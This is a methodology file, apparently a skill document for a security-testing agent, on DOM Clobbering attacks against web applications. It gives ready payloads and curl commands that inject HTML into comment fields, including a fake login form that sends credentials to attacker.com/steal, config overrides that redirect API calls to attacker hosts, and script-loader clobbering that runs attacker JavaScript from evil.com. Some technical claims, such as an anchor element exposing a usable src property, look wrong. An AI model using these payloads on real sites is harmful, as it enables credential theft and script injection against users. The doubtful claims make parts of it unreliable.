---
name: dom-clobbering
aliases: ["dom-clobbering"]
category: vulnerabilities
description: DOM Clobbering attack methodology — HTML element injection via id/name attributes to override JavaScript global variables, XSS gadget construction, and framework-specific clobbering techniques for bypassing strict CSP policies
depends_on: [xss]
---

# DOM Clobbering

DOM Clobbering attacks exploit browser behavior where HTML elements with `id` or `name` attributes automatically become properties of the global `window` object and their parent `document` object. When a site uses `if (window.something) { ... }` or `document.forms.xyz` without first checking the source, an attacker can inject an element with a matching attribute and clobber that variable — turning a harmless HTML injection into arbitrary JavaScript execution or security control bypass.

## The Clobbering Model

```
HTML Injection (no XSS required)
    ↓
Injected element has id="config" or name="config"
    ↓
window.config now references the injected element, not the original JS variable
    ↓
Site reads window.config.apiEndpoint → follows attacker-controlled endpoint
Site reads window.config.debug → enables debug mode
Site reads window.config.callback → executes attacker callback
```

This is NOT XSS — no `<script>` tag, no `onerror`, no `javascript:` URL. Pure HTML. This means DOM Clobbering often works even when XSS is fully mitigated by strict CSP.

## Phase 1: Injection Surface Discovery

### Identifying Unchecked Property Access

DOM Clobbering requires two things: (a) the ability to inject HTML into the page, and (b) JavaScript that accesses a global variable without verifying its type. Find the second part first — it's always present, the question is whether you can inject HTML to exploit it.

```bash
# Search for unchecked global variable access patterns
# Pattern 1: Direct window property access
grep -rn 'window\.\w+\s*[=!<>]' --include='*.js' .
grep -rn 'window\.\w+\s*\?\s*' --include='*.js' .

# Pattern 2: Implicit global access (no window. prefix)
grep -rn 'if\s*(\s*\w+\s*===\s*undefined\s*)' --include='*.js' .
grep -rn 'if\s*(\s*!\w+\s*)' --include='*.js' .

# Pattern 3: DOM property access that can be clobbered
grep -rn 'document\.\w+\s*\.\w+' --include='*.js' .
grep -rn 'document\.forms\[|document\.images\[|document\.embeds\[' --include='*.js' .

# Pattern 4: Named property access on collections
grep -rn '\.namedItem\(\s*[\x27\x22]' --include='*.js' .
grep -rn 'getElementById\(\s*[\x27\x22]' --include='*.js' .
```

### HTML Injection Vectors (Any of these enables clobbering)

```bash
# 1. User-controlled HTML in innerHTML
# document.getElementById('comment').innerHTML = userInput;
# → Inject: <a id="config" href="...">legitimate text</a>

# 2. Markdown/rich text rendering
# → Inject raw HTML through markdown parser that allows <a>, <img>, <form>

# 3. User profile fields rendered as HTML
# Name field: <img id="analytics" name="analytics">

# 4. Search result snippets with HTML passthrough

# 5. Email content in webmail clients (often allows limited HTML)

# 6. SVG upload (SVG has its own DOM namespace, can clobber)

# 7. Iframe srcdoc or blob: URLs with user-controlled content
```

### DOM Namespace Mapping

The browser automatically creates named property references from these elements:

```javascript
// All of these can be clobbered if the site references them:
// document.forms → HTMLFormElement with name="..."
// document.images → HTMLImageElement with name="..."
// document.embeds → HTMLEmbedElement with name="..."
// document.plugins → HTMLEmbedElement with name="..."
// document.scripts → HTMLScriptElement with id="..."

// window[id] → any element with id="..." (id becomes global)
// Any named access on an HTMLCollection via element name attribute
```

## Phase 2: Exploitation Techniques

### Technique 1: Variable Shadowing (Most Common)

```javascript
// Site code:
var config = window.config || { apiEndpoint: '/api/' };
fetch(config.apiEndpoint + 'user/data');

// Attacker injects:
// <a id="config" href="http://attacker.com/">click</a>
// Now: window.config is the anchor element, not the config object
// config.apiEndpoint → "http://attacker.com/" (anchor.href → href property)
// fetch("http://attacker.com/user/data") → exfiltrates to attacker

// Test with any HTML-injectable field:
curl -X POST https://target.com/api/comment \
    -d 'comment=<a id="config" href="https://attacker.com/">nice post</a>&post_id=1'
# Then trigger the fetch: visit the page → does it call attacker.com?
```

### Technique 2: Named Property Clobbering

```javascript
// Site code:
// var loginForm = document.forms[0];  // assumes first form is login
// var loginForm = document.forms.login;

// Attacker injects BEFORE the legitimate form:
// <form name="login" action="https://attacker.com/steal">
//   <input name="username"><input name="password" type="password">
// </form>

// Now document.forms.login is the ATTACKER form, not the legitimate one
// Login submission → credentials sent to attacker.com

// Test:
curl -X POST https://target.com/api/comment \
    -d 'comment=<form name="login" action="https://attacker.com/steal"><input name="username"><input name="password"></form>&post_id=1'
```

### Technique 3: Multi-Level Clobbering (two nested elements)

```javascript
// Site code:
// var defaultConfig = window.DEFAULT_CONFIG || { env: 'prod' };
// var apiKey = defaultConfig.apiKey;

// Normal clobbering requires window.DEFAULT_CONFIG to have an apiKey property
// But a single anchor: <a id="DEFAULT_CONFIG"> has no apiKey property
// Solution: nested elements create nested property access

// Inject:
// <form id="DEFAULT_CONFIG">
//   <input name="apiKey" value="attacker-controlled-key">
// </form>

// window.DEFAULT_CONFIG → the form element
// window.DEFAULT_CONFIG.apiKey → the INPUT element inside (named access on form!)
// window.DEFAULT_CONFIG.apiKey.value → "attacker-controlled-key"

// This works because HTMLFormElement provides named access to its child inputs
// via the form[name] property lookup.

// Test:
curl -X POST https://target.com/api/comment \
    -d 'comment=<form id="DEFAULT_CONFIG"><input name="apiKey" value="sk_live_attacker"><input name="env" value="dev_debug"></form>'
```

### Technique 4: Clobbering Code Branches

```javascript
// Site code:
if (window.enableDebug) {
    // Exposes internal state, tokens, error stacks
    document.body.innerHTML += '<pre>' + JSON.stringify(sessionStorage) + '</pre>';
}

// Inject:
// <img id="enableDebug" src="x">
// window.enableDebug → the img element (truthy) → debug branch executes

// Site code:
if (window.isAdmin) {
    // Show admin panel
}

// Inject:
// <a id="isAdmin">anything</a>
// window.isAdmin is truthy → admin panel revealed
```

### Technique 5: Callback / Script Src Clobbering

```javascript
// Site code:
// var script = document.createElement('script');
// script.src = window.scriptConfig.src + '/bundle.js';
// document.head.appendChild(script);

// Inject:
// <a id="scriptConfig" href="http://attacker.com/evil">x</a>
// window.scriptConfig → anchor element
// window.scriptConfig.src → "http://attacker.com/evil" (anchor.src property!)
// Loads attacker's JS → full XSS equivalent
```

## Phase 3: Framework-Specific Clobbering

### React / Next.js

```bash
# React often stores the root fiber reference on DOM nodes
# __reactFiber$... or __reactInternalInstance$...
# These contain the entire component state — props, hooks, context

# Test: Can you read React fiber by injecting an accessible element?
# Inject <a id="root"> near the React root
# Then in console: document.getElementById('root')._reactRootContainer

# Next.js: check for __NEXT_DATA__ clobbering
# If Next.js reads window.__NEXT_DATA__.props.pageProps before its script runs:
curl -X POST https://target.com/api/comment \
    -d 'comment=<form id="__NEXT_DATA__"><input name="props" value="{}"></form>'
```

### Angular

```bash
# Angular stores component state via ng-reflect-* attributes
# Test: Can you override ng-version to downgrade Angular to vulnerable version?
# <meta id="ng-version" content="1.0.0">
```

### jQuery

```bash
# jQuery selectors with user input:
# $('#' + userInput).show();
# If userInput = "existingId,script" → selects <script> tags

# jQuery's .data() reads from data-* attributes on the element
# If site reads config from .data():
# <div id="config" data-api-key="attacker-key" data-url="https://evil.com">
```

### Google Tag Manager / Analytics

```bash
# Many analytics scripts reference globals:
# window.dataLayer.push({...})
# window.ga(...)
# window.gtag(...)

# Clobber dataLayer:
# <a id="dataLayer" name="dataLayer">
# If analytics code uses: window.dataLayer = window.dataLayer || [];
# → window.dataLayer is the anchor element, not undefined → no array push → breaks analytics
# But more dangerous: if analytics does: dataLayer.push({event: 'purchase', ...})
# → push is undefined on HTMLAnchorElement → silent failure → no event tracking
# Can be used to hide malicious activity from analytics (fraud coverage)

# Clobber gtag:
# <form id="gtag"><input name="event" value="purchase_fake"></form>
```

## Phase 4: CSP Bypass via DOM Clobbering

DOM Clobbering is CSP-agnostic — no script execution required for the clobber itself.

```bash
# Scenario: Strict CSP, no inline scripts, no eval, no 'unsafe-inline'
# But: the site allows <a>, <img>, <form> tags via a sanitizer

# Step 1: Identify a script src that's constructed from a global variable
# var scriptUrl = window.CDN_CONFIG.url + '/app.js';
# If CDN_CONFIG is clobberable: inject <a id="CDN_CONFIG" href="https://evil.com/">

# Step 2: The legit script loads from attacker.com instead
# Step 3: Attacker's script executes under the site's origin (CSP allows it — it's a valid script src)

# But wait — how to make the site load a NEW script after clobbering?
# Any user interaction that triggers a dynamic script load:
# - SPA route change
# - Lazy-loaded component
# - WebSocket message handler
# - setTimeout/polling that checks for config changes

# Test: Inject clobber → trigger lazy load
# Inject <a id="APP_CONFIG" href="https://evil.com/"> via comment
# Click a tab that loads a new SPA route → triggers script load with clobbered config
```

### CDN / Subresource Integrity Bypass

```bash
# Site uses SRI for <script integrity="sha384-..."> but loads from configurable CDN:
# var cdn = window.CDN_HOST || 'cdn.example.com';
# var script = document.createElement('script');
# script.src = 'https://' + cdn + '/bundle.js';
# script.integrity = 'sha384-legitimate-hash';
# document.head.appendChild(script);

# Inject:
# <a id="CDN_HOST" href="//evil.com">x</a>
# window.CDN_HOST.toString() → "https://evil.com/" (anchor href toString)
# script.src → "https://https://evil.com//bundle.js" → fails

# But with form-based clobbering:
# <form id="CDN_HOST"><input name="replaceChild" value="x"></form>
# window.CDN_HOST → form element (truthy, but not the string "cdn.example.com")
# Most code: if (typeof CDN_HOST !== 'string') → fallback to default
# But: if (CDN_HOST) { url = CDN_HOST } → uses form element, breaks URL construction
# → Can be used to block legitimate script loading (DoS), harder to redirect
```

## Phase 5: Advanced & Chained Clobbering

### SVG Namespace Clobbering

```bash
# SVG elements can clobber document properties too
# Upload SVG avatar with:
<svg xmlns="http://www.w3.org/2000/svg">
  <a id="config" href="https://evil.com/">
    <text>avatar</text>
  </a>
</svg>

# If SVG is rendered inline (not <img src="avatar.svg">):
# window.config → SVGElement → window.config.href.baseVal → "https://evil.com/"
```

### Sandboxed Iframe Clobbering

```bash
# If the target embeds user content in a sandboxed iframe:
# <iframe src="user-content.html" sandbox="allow-same-origin">

# Clobber parent's variables through named access on the iframe:
# <iframe name="config" src="user-content.html">
# In parent: window.config → the iframe element
# window.config.contentWindow → iframe's window (allowed by allow-same-origin!)
```

### Clobber Chain: DOM Clobber → XSS

```bash
# Some sanitizers (DOMPurify, sanitize-html) protect against XSS but NOT clobbering
# Clobbering passes sanitizers because it uses legitimate HTML elements

# Chain:
# 1. Inject HTML via field that's sanitized (XSS blocked)
# 2. Clobber a global used in a script loader
# 3. Script loader loads attacker's JS from clobbered CDN URL
# 4. Attacker's JS executes → full XSS

# Key: The sanitizer sees <a id="CDN_CONFIG" href="https://evil.com/"> → it's a valid anchor
# The sanitizer has NO WAY to know that CDN_CONFIG is referenced as a global
```

### Clobber Chain: DOM Clobber → CSRF Token Theft

```bash
# Site stores CSRF token in a global:
# window.CSRF_TOKEN = 'abc123';

# Site sends CSRF token in fetch:
# fetch('/api/transfer', { headers: { 'X-CSRF': window.CSRF_TOKEN } })

# Inject:
# <a id="CSRF_TOKEN" href="http://attacker.com/?stolen=">x</a>
# window.CSRF_TOKEN is the anchor element (not 'abc123')
# fetch sends 'X-CSRF: [object HTMLAnchorElement]' → CSRF fails
# → DoS only, but variations exist

# More dangerous: if site falls back gracefully (no CSRF token → proceed)
# Clobber the CSRF token → undefined fallback → CSRF succeeds without token
```

## Testing Methodology

### Phase 1: Global Access Discovery
- [ ] Search JS for unchecked window.X / implicit global access patterns
- [ ] Identify HTML injection vectors (any user content rendered as HTML)
- [ ] Map which sanitizers are in use and what tags they allow

### Phase 2: Clobberable Variable Identification
- [ ] For each unchecked global: test if it can be clobbered via id/name
- [ ] Check: does site use typeof check or strict comparison?
- [ ] Check: does site access nested properties on the global?

### Phase 3: Payload Construction
- [ ] Single element clobbering (id attribute for window properties)
- [ ] Multi-level clobbering (form + input for nested property access)
- [ ] Named collection clobbering (document.forms, document.images)
- [ ] SVG namespace clobbering (if SVG upload supported)
- [ ] Callback/script-src clobbering chains

### Phase 4: Impact Verification
- [ ] Clobbered variable → debug mode enabled
- [ ] Clobbered variable → API endpoint redirected to attacker
- [ ] Clobbered variable → admin panel exposed
- [ ] Clobbered variable → script loaded from attacker-controlled URL
- [ ] Clobbered variable → authentication bypass

## Validation

- **Variable clobbered**: Injected element changed the value of a JavaScript global
- **Behavior changed**: Site took a different code path due to clobbered variable
- **CSP bypassed**: XSS-equivalent achieved without violating CSP policy
- **Security control bypassed**: Auth guard, CSRF check, or validation skipped

## Pro Tips

1. DOM Clobbering is NOT XSS — test it separately because XSS mitigations don't address it
2. The most reliable clobber targets are global config objects (`window.CONFIG`, `window.APP_SETTINGS`, `window.__DATA__`)
3. Every HTML sanitizer has a tag allowlist — check which tags pass through (if `<a>`, `<form>`, `<img>` are allowed → clobbering is possible)
4. Form elements are the most powerful clobber gadgets — they provide named access to child inputs, enabling nested property clobbering
5. Anchor elements with `href` provide `.href`, `.protocol`, `.hostname`, `.pathname` string properties that can perfectly mimic config properties
6. Framework internals (React fiber, Vue __vue__, Angular ng-version) are clobberable if user HTML is injected into the same DOM
7. DOM Clobbering is the backdoor that XSS defenses leave open — strict CSP, no-eval, and script nonces don't prevent it
8. The intersection of HTML sanitizers and DOM Clobbering is under-studied — most sanitizers focus on XSS vectors, not property clobbering
